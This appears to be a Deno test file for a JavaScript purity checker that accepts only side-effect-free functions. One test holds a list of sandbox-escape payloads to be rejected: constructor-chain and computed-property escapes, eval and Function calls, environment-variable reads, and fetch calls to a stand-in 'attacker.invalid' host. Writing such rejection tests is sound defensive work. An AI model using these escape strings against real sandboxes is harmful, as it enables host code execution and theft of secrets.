import {
  assertEquals,
  assertThrows,
} from "https://deno.land/std@0.174.0/testing/asserts.ts";
import {
  compilePureFunction,
  functionBody,
  isPureFunction,
} from "./purity.ts";

Deno.test("isPureFunction allows genuine pure functions", () => {
  const validFunctions = [
    `function f(x) {
      if (x < 2) return false;
      for (let i = 2; i * i <= x; i++) {
        if (x % i === 0) return false;
      }
      return true;
    }`,
    `function f(x) {
      return x.sort((a, b) => a.age - b.age);
    }`,
    `const f = (x) => {
      return x.sort((a, b) => a.age - b.age);
    };`,
    `const f = (x) => x * 2 + Math.floor(x / 2);`,
    `function f(x) {
      return x.split('\\n').map(s => s.replace(/^[^\\n:]*:\\s*/, '')).join(' ').trim();
    }`,
    `function f(x) {
      const parts = x.split(':');
      return parts[0];
    }`,
    `function f(x) {
      const out = { count: 0 };
      for (const item of Object.keys(x)) {
        out.count += item.length;
      }
      return out.count;
    }`,
  ];

  for (const code of validFunctions) {
    assertEquals(isPureFunction(code), true, `expected pure: ${code}`);
  }
});

Deno.test("compilePureFunction executes valid pure functions accurately", () => {
  const isPrime = compilePureFunction<number, boolean>(
    `function f(x) {
      if (x < 2) return false;
      for (let i = 2; i * i <= x; i++) {
        if (x % i === 0) return false;
      }
      return true;
    }`,
  );
  assertEquals([1, 2, 4, 44, 53].map(isPrime), [false, true, false, false, true]);

  const sortByAge = compilePureFunction<
    Array<{ name: string; age: number }>,
    Array<{ name: string; age: number }>
  >(`const f = (x) => { return x.sort((a, b) => a.age - b.age); };`);
  assertEquals(
    sortByAge([{ name: "a", age: 10 }, { name: "b", age: 2 }]),
    [{ name: "b", age: 2 }, { name: "a", age: 10 }],
  );

  const dbl = compilePureFunction<number, number>(`const f = (x) => x * 2;`);
  assertEquals(dbl(21), 42);

  const fact = compilePureFunction<number, number>(
    `function f(x) { return x <= 1 ? 1 : x * f(x - 1); }`,
  );
  assertEquals(fact(5), 120);

  // Comment braces cannot trick functionBody into slicing outside the AST body
  assertEquals(
    functionBody(`/* { */ function f(x) { return x; } /* } */`).trim(),
    "return x;",
  );
});

Deno.test("isPureFunction rejects host RCE and AST sandbox escapes fail-closed", () => {
  const maliciousPayloads = [
    // Direct host globals / side effects inside function body
    `function f(x) { fetch("https://attacker.invalid"); return x; }`,
    `function f(x) { return Deno.env.toObject(); }`,
    `function f(x) { return process.env; }`,
    `function f(x) { console.log(x); return x; }`,
    // Constructor / prototype chain escapes
    `function f(x) { return "".constructor.constructor("return Deno")(); }`,
    `function f(x) { return (() => {}).constructor("return process")(); }`,
    `function f(x) { return x.__proto__.constructor.constructor("return 1")(); }`,
    `function f(x) { return Object.prototype; }`,
    `function f(x) { return Object.getPrototypeOf(x); }`,
    `function f(x) { const o = Object; return o; }`,
    // Computed property / bracket escapes
    `function f(x) { const k = "con" + "structor"; return ""[k][k]("return Deno")(); }`,
    `function f(x) { return x["constructor"]; }`,
    `function f(x) { return x[x]; }`,
    // Destructuring escapes
    `function f(x) { const { constructor: C } = ""; return C; }`,
    `function f(x) { const { ["con" + "structor"]: C } = ""; return C; }`,
    `function f(x) { const { "constructor": C } = ""; return C; }`,
    // Unicode identifier escape bypass
    `function f(x) { return "".\\u0063onstructor; }`,
    // this / globalThis / Function / eval / arguments / Reflect / Proxy
    `function f(x) { return this; }`,
    `function f(x) { return globalThis; }`,
    `function f(x) { return (0, eval)("1"); }`,
    `function f(x) { return new Function("return 1")(); }`,
    `function f(x) { return arguments.callee; }`,
    `function f(x) { return Reflect.get({}, "constructor"); }`,
    `function f(x) { return new Proxy({}, {}); }`,
    `function f(x) { return x.toString.call(x); }`,
    // Async / generator functions (AsyncFunction / GeneratorFunction constructors)
    `async function f(x) { return x; }`,
    `function* f(x) { yield x; }`,
    // Parser / brace-slicer differentials & multi-statement programs
    `function f(x) { return "{"; } function g() { return "}"; }`,
    `function f(x) { return x; } fetch("https://attacker.invalid");`,
    `<!-- comment\nfunction f(x) { return x; }`,
    // Unsafe statements / operators / object features
    `function f(x) { x = 1; return x; }`,
    `function f(x) { x.a = 1; return x; }`,
    `function f(x) { return { __proto__: null }; }`,
    `function f(x) { return { get a() { return 1; } }; }`,
    `function f(x) { return { ["a"]: 1 }; }`,
    `function f(x) { try { return x; } catch (e) { return e.stack; } }`,
    `function f(x) { class A {} return A; }`,
    `function f(x) { return String\`hello\`; }`,
    `function f(x) { with (x) { return a; } }`,
    `function f(x) { delete x.a; return x; }`,
    `not valid javascript !!!`,
  ];

  for (const payload of maliciousPayloads) {
    assertEquals(isPureFunction(payload), false, `expected rejected: ${payload}`);
    assertThrows(() => functionBody(payload), Error, undefined, `functionBody should throw: ${payload}`);
    assertThrows(() => compilePureFunction(payload), Error, undefined, `compilePureFunction should throw: ${payload}`);
  }
});
